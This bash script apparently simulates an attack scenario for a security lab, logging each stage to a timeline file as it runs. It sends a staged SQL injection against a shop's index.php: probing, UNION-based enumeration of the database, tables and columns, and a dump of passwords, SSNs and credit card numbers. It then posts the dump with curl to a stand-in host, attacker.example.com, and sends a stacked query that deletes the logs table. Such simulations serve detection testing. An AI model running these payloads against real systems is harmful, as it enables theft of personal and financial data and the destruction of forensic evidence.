#!/bin/bash
#
# Scenario 4: Data Exfiltration - Attack
# SQL injection and data exfiltration
#

set -euo pipefail

TARGET="${TARGET:-localhost}"
TIMELINE_FILE="${SCENARIO_RUN_DIR}/attack_timeline.json"

echo "[]" > "$TIMELINE_FILE"

log_attack() {
    local stage="$1"
    local description="$2"
    echo "[ATTACK] $description"

    python3 -c "
import json
timeline = json.load(open('$TIMELINE_FILE'))
timeline.append({
    'timestamp': '$(date -u +"%Y-%m-%dT%H:%M:%SZ")',
    'epoch': $(date +%s),
    'stage': '$stage',
    'description': '$description'
})
json.dump(timeline, open('$TIMELINE_FILE', 'w'), indent=2)
" 2>/dev/null || true
}

log_attack "start" "Beginning SQL injection attack"

# Stage 1: Reconnaissance
log_attack "reconnaissance" "Web application enumeration"
curl -s "http://$TARGET/shop/" >/dev/null 2>&1 || true
sleep 2

# Stage 2: SQL injection discovery
log_attack "initial_access" "Testing for SQL injection"
curl -s "http://$TARGET/shop/index.php?id=1'" >/dev/null 2>&1 || true
sleep 2

curl -s "http://$TARGET/shop/index.php?id=1 OR 1=1" >/dev/null 2>&1 || true
sleep 2

# Stage 3: Database enumeration
log_attack "execution" "Enumerating database structure"
curl -s "http://$TARGET/shop/index.php?id=1 UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL--" >/dev/null 2>&1 || true
sleep 2

curl -s "http://$TARGET/shop/index.php?id=1 UNION SELECT 1,database(),user(),4,5,6--" >/dev/null 2>&1 || true
sleep 2

# Stage 4: Extract table names
log_attack "execution" "Extracting database table names"
curl -s "http://$TARGET/shop/index.php?id=1 UNION SELECT 1,table_name,3,4,5,6 FROM information_schema.tables--" >/dev/null 2>&1 || true
sleep 2

# Stage 5: Extract column names
log_attack "execution" "Extracting column names"
curl -s "http://$TARGET/shop/index.php?id=1 UNION SELECT 1,column_name,3,4,5,6 FROM information_schema.columns WHERE table_name='users'--" >/dev/null 2>&1 || true
sleep 2

# Stage 6: Extract all user data
log_attack "exfiltration" "Extracting sensitive user data"
for i in {1..4}; do
    curl -s "http://$TARGET/shop/index.php?id=$i" >/tmp/exfil_$i.txt 2>&1 || true
    sleep 1
done

# Stage 7: Bulk data dump
log_attack "exfiltration" "Performing bulk data dump"
curl -s "http://$TARGET/shop/index.php?id=1 UNION SELECT id,username,email,password,ssn,credit_card FROM users--" >/tmp/full_dump.txt 2>&1 || true
sleep 2

# Stage 8: Simulate exfiltration to external server
log_attack "exfiltration" "Exfiltrating data to external server"
curl -s -d @/tmp/full_dump.txt "http://attacker.example.com/receive" >/dev/null 2>&1 || true
sleep 2

# Stage 9: Cleanup traces (anti-forensics)
log_attack "defense_evasion" "Attempting to clean attack traces"
curl -s "http://$TARGET/shop/index.php?id=1; DELETE FROM logs WHERE 1=1--" >/dev/null 2>&1 || true
sleep 1

log_attack "complete" "Data exfiltration attack complete"

echo "[ATTACK] Timeline saved to: $TIMELINE_FILE"

# Cleanup
rm -f /tmp/exfil_*.txt /tmp/full_dump.txt 2>/dev/null || true

exit 0
